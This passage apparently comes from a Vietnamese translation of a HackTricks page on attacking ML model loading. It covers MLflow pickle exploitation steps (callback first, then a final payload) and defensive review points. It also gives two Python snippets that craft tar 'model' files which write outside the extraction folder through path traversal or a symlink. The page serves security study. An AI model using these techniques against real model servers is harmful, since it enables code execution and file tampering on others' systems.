Kích hoạt thao tác **tải mô hình hiện có**, chẳng hạn như dự đoán, chấm điểm hoặc triển khai. Đừng huấn luyện lại trước, vì việc huấn luyện có thể thay thế artifact độc hại bằng một mô hình mới. Lỗi ứng dụng không chứng minh rằng việc khai thác đã thất bại: reducer trả về mã trạng thái thoát dạng số nguyên của lệnh thay vì một mô hình có thể sử dụng. Bắt đầu bằng một tác động phụ có thể quan sát được, chẳng hạn như callback ICMP hoặc HTTP, rồi thay thế bằng payload cuối cùng.<sup>[[20]](#references)</sup>

Trong quá trình đánh giá, hãy phân biệt quyền tạo lần chạy với quyền ghi đè artifact thuộc về một lần chạy khác. Rà soát xác thực và quyền cập nhật theo từng lần chạy, kiểm tra các thay đổi bất thường đối với `python_model.pkl`, đồng thời xem nguồn gốc và tính toàn vẹn của mô hình là một phần của ranh giới thực thi. Mã MLflow hiện tại cũng hỗ trợ đặt `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` và khuyến nghị dùng artifact mô hình-from-code thay vì tải dữ liệu cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Máy chủ mô hình và hạ tầng ML bị lộ

Tải một mô hình độc hại không phải là cách duy nhất để thực thi mã trên hạ tầng ML. API gửi tác vụ, endpoint xác thực mã và thao tác kéo mô hình từ registry của các dịch vụ AI tự lưu trữ đều có thể dẫn đến thực thi mã mà không cần tệp mô hình nào. Xem [Các dịch vụ AI tự lưu trữ bị lộ](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Mô hình dẫn đến tấn công Path Traversal

Như đã đề cập trong [**bài đăng blog này**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), hầu hết định dạng mô hình được các framework AI khác nhau sử dụng đều dựa trên tệp lưu trữ, thường là `.zip`. Do đó, có thể lợi dụng các định dạng này để thực hiện tấn công path traversal, cho phép đọc các tệp bất kỳ từ hệ thống nơi mô hình được tải.<sup>[[16]](#references)</sup>

Ví dụ, với đoạn mã sau, bạn có thể tạo một mô hình sẽ tạo tệp trong thư mục `/tmp` khi được tải:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Hoặc, với đoạn mã sau, bạn có thể tạo một mô hình sẽ tạo liên kết tượng trưng đến thư mục `/tmp` khi được tải:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Đi sâu: Giải tuần tự hóa .keras của Keras và săn tìm gadget

Để xem hướng dẫn chuyên sâu về nội bộ .keras, RCE qua lớp Lambda, vấn đề nhập tùy ý trong các phiên bản ≤ 3.8 và cách tìm gadget sau khi sửa lỗi bên trong danh sách cho phép, hãy xem:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Blog OffSec – "CVE-2024-12029 – Giải tuần tự hóa dữ liệu không đáng tin cậy của InvokeAI"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit bản vá InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Tài liệu mô-đun Metasploit của Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – các cân nhắc bảo mật đối với torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blog ZDI – CVE-2025-23298: Thực thi mã từ xa trong NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Thông báo bảo mật của ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit bản vá Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Bộ nạp dễ bị tấn công trước khi vá (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [PoC checkpoint độc hại (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Bộ nạp sau khi vá (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Bộ biến đổi của Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Thực thi mã từ xa với các định dạng và thư viện AI/ML hiện đại](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Tài liệu Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit danh sách chặn Hydra (cảnh báo về RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – Từ SQLi đến RCE: Khai thác Checkpointer của LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Biến lỗi Archive Slip thành các khoản tiền thưởng AI/ML giá trị cao](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Thông báo bảo mật của Snyk và bằng chứng khái niệm PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Nguồn MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API REST MLflow – các endpoint tải xuống và tải lên hiện vật](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Phân loại cách né tránh trình quét tĩnh MLTracer của Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Phát hiện mô hình độc hại bằng MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Triển khai `_load_from_bytes` của bộ lưu trữ PyTorch](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Ánh xạ tương thích `find_class` của pickle trong CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Ánh xạ nhập `_compat_pickle` của CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load của PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Mô-đun truy cập HTTP của Nginx: quy tắc cho phép/từ chối khớp đầu tiên](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
